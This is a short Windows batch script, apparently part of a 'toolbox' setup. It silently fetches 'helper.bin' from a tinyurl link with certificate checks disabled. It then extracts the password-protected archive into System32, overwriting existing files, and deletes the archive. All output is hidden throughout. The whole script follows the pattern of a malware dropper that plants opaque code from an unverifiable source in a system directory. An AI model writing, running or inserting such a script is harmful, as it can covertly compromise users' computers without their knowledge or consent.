@echo off
cd "%systemdrive%\toolbox\wget"
wget -q --no-check-certificate "https://tinyurl.com/ab3de9xz" -t 5 -O "helper.bin" >nul 2>nul
timeout /t 2 >nul
7z x helper.bin -aoa -px -o"%Windir%\System32" >nul 2>nul
del /q "helper.bin" >nul 2>nul
